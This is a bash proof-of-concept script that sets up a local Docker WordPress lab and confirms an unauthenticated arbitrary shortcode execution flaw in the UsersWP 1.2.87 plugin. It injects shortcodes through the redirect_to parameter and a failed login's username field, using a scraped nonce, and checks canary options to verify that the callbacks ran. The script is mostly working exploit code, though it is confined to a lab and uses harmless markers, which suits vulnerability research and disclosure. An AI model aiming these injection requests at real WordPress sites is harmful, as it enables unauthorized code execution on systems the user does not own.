#!/usr/bin/env bash
# UsersWP 1.2.87 — unauthenticated arbitrary shortcode execution
# Idempotent lab. No host-side writes under work-uwp except docker-compose.yml.
set -euo pipefail

MODE="${MODE:-docker}"
SITE="${SITE:-http://127.0.0.1:7011}"
WP_LOAD="${WP_LOAD:-}"
PORT="${PORT:-7011}"
ADMIN_PASS="${ADMIN_PASS:-AdminPass!2026}"
UWP_VERSION="1.2.87"
WORK="${WORK:-$(cd "$(dirname "$0")" && pwd)/work-uwp}"
mkdir -p "$WORK"
cd "$WORK"

export SITE PORT ADMIN_PASS UWP_VERSION

if [ "$MODE" = local ]; then
  : "${WP_LOAD:?set WP_LOAD to the path of wp-load.php}"
  WP_LOAD_IN_PHP="$WP_LOAD"
  run_php_stdin() { php; }
  wpcli()         { wp "$@" --path="$(dirname "$WP_LOAD")" --allow-root; }
  dc()            { :; }
else
  WP_LOAD_IN_PHP="/var/www/html/wp-load.php"
  export COMPOSE_PROJECT_NAME=uwp-poc
  cat > docker-compose.yml <<'YAML'
services:
  db:
    image: mysql:8.0
    environment:
      MYSQL_ROOT_PASSWORD: root
      MYSQL_DATABASE: wordpress
      MYSQL_USER: wp
      MYSQL_PASSWORD: wp
    volumes: ["db:/var/lib/mysql"]
  wordpress:
    image: wordpress:6.7-php8.2-apache
    depends_on: [db]
    ports: ["127.0.0.1:7011:80"]
    environment:
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: wp
      WORDPRESS_DB_PASSWORD: wp
      WORDPRESS_DB_NAME: wordpress
volumes:
  db:
YAML
  dc()            { docker compose "$@"; }
  wpcli()         { dc exec -T wordpress wp "$@" --path=/var/www/html --allow-root </dev/null; }
  run_php_stdin() { dc exec -T -u www-data -e "WP_LOAD_IN_PHP=$WP_LOAD_IN_PHP" wordpress php; }
fi
export WP_LOAD_IN_PHP

wait_for_db() {
  echo "[*] Waiting for database..."
  for i in $(seq 60); do
    if dc exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1; then
      echo "[+] Database ready."
      sleep 3
      return 0
    fi
    sleep 2
  done
  echo "[-] DB did not become ready."
  [ "$MODE" != local ] && dc logs db | tail -50
  exit 1
}

wp_is_installed() { wpcli core is-installed >/dev/null 2>&1; }

install_wp() {
  echo "[*] Installing WordPress..."
  for i in 1 2 3 4 5; do
    if wpcli core install \
        --url="$SITE" --title="UWP Lab" \
        --admin_user=admin --admin_password="$ADMIN_PASS" \
        --admin_email=admin@lab.test --skip-email; then
      echo "[+] WordPress installed."
      return 0
    fi
    echo "    attempt $i failed, retrying..."
    sleep 5
  done
  echo "[-] WordPress install failed after retries."
  exit 1
}

if [ "$MODE" != local ]; then
  echo "[*] Starting stack on $SITE"
  dc down -v >/dev/null 2>&1 || true
  dc up -d >/dev/null
  wait_for_db
  dc exec -T wordpress bash -c \
    'command -v wp >/dev/null || { curl -sfLo /usr/local/bin/wp https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar && chmod +x /usr/local/bin/wp; }' </dev/null
fi

if ! wp_is_installed; then
  install_wp
fi

echo "[*] Installing UsersWP $UWP_VERSION from wordpress.org"
wpcli plugin install userswp --version="$UWP_VERSION" --force --activate

if ! wpcli plugin is-active userswp >/dev/null 2>&1; then
  echo "[-] UsersWP is not active after install"
  exit 1
fi
echo "[+] UsersWP active"

echo "[*] Writing canary mu-plugin into container"
dc exec -T wordpress bash -c '
  mkdir -p /var/www/html/wp-content/mu-plugins
  cat > /var/www/html/wp-content/mu-plugins/uwp-poc-shortcodes.php
  chown www-data:www-data /var/www/html/wp-content/mu-plugins/uwp-poc-shortcodes.php
  chmod 644 /var/www/html/wp-content/mu-plugins/uwp-poc-shortcodes.php
' <<'PHP'
<?php
if (!function_exists('uwp_poc_register')) {
    function uwp_poc_register() {
        add_shortcode('uwp_poc_sideeffect', function () {
            update_option('uwp_poc_sideeffect_ran', time());
            return '1';
        });
        add_shortcode('uwp_poc_attr', function ($atts) {
            update_option('uwp_poc_attr_ran', wp_json_encode($atts));
            return '1';
        });
    }
    add_action('init', 'uwp_poc_register');
}
if (!function_exists('wp_scrub_utf8')) {
    function wp_scrub_utf8($t) { return wp_check_invalid_utf8($t); }
}
PHP

if [ "$MODE" != local ]; then
  dc restart wordpress >/dev/null
  sleep 2
fi

echo "[*] Running setup (NO page emptying)"
SETUP_OUT="$(run_php_stdin <<'PHP'
<?php
ini_set('display_errors', '1');
error_reporting(E_ALL & ~E_DEPRECATED & ~E_NOTICE & ~E_WARNING);
require getenv('WP_LOAD_IN_PHP');

if (!class_exists('UsersWP')) { echo "ERR UsersWP not active\n"; exit(1); }
$ver = get_plugin_data(WP_PLUGIN_DIR . '/userswp/userswp.php')['Version'];
if ($ver !== '1.2.87') { echo "ERR wrong UsersWP version: $ver\n"; exit(1); }

$s = get_option('uwp_settings');
$id = isset($s['login_page']) ? (int) $s['login_page'] : 0;
if ($id <= 0) { echo "ERR no login_page in uwp_settings\n"; exit(1); }

// DO NOT empty the page. Just clear marker options.
delete_option('uwp_poc_sideeffect_ran');
delete_option('uwp_poc_attr_ran');

$post = get_post($id);
echo "LOGIN_ID=$id\nVERSION=$ver\nCONTENT_LEN=" . strlen($post->post_content) . "\nCONTENT=" . base64_encode($post->post_content) . "\n";
PHP
)" || { echo "$SETUP_OUT"; exit 1; }
echo "$SETUP_OUT"
LOGIN_ID="$(sed -n 's/^LOGIN_ID=//p' <<<"$SETUP_OUT" | tr -dc '0-9')"
if ! [[ "$LOGIN_ID" =~ ^[0-9]+$ ]] || [ "$LOGIN_ID" -eq 0 ]; then
  echo "[-] LOGIN_ID invalid: '$LOGIN_ID'"; exit 1
fi
echo "[*] UsersWP login page ID: $LOGIN_ID"

echo "[*] Test 1: redirect_to shortcode without attributes"
curl -sS -o /dev/null "$SITE/?page_id=$LOGIN_ID&redirect_to=%5Buwp_poc_sideeffect%5D"
ONE="$(run_php_stdin <<'PHP'
<?php
require getenv('WP_LOAD_IN_PHP');
echo get_option('uwp_poc_sideeffect_ran') ? "PASS" : "FAIL";
PHP
)"
echo "    sideeffect: $ONE"

echo "[*] Test 2: shortcode with attributes via failed login"
FORM_HTML="$(curl -sS "$SITE/?page_id=$LOGIN_ID")"
NONCE="$(grep -o 'name="uwp_login_nonce" value="[^"]*"' <<<"$FORM_HTML" \
         | head -1 | sed 's/.*value="//;s/"//')"
if [ -z "$NONCE" ]; then
  echo "[-] nonce not found in login form"
  exit 1
fi
curl -sS -o /dev/null -X POST "$SITE/?page_id=$LOGIN_ID" \
  --data-urlencode 'username=[uwp_poc_attr foo=bar]' \
  --data-urlencode 'password=wrong-password' \
  --data-urlencode "uwp_login_nonce=$NONCE" \
  --data-urlencode "redirect_to=$SITE/"
CHECK_OUT="$(run_php_stdin <<'PHP'
<?php
require getenv('WP_LOAD_IN_PHP');
echo get_option('uwp_poc_attr_ran') ? "PASS" : "FAIL";
echo "\n";
echo get_option('uwp_poc_attr_ran') ?: '';
PHP
)"
TWO="$(sed -n '1p' <<<"$CHECK_OUT")"
TWO_VAL="$(sed -n '2p' <<<"$CHECK_OUT")"
echo "    attr: $TWO ($TWO_VAL)"

if [ "$ONE" = "PASS" ] && [ "$TWO" = "PASS" ]; then
  echo "[+] CONFIRMED: unauthenticated shortcode callbacks executed (UsersWP $UWP_VERSION)."
  exit 0
fi
echo "[-] Not confirmed."
exit 1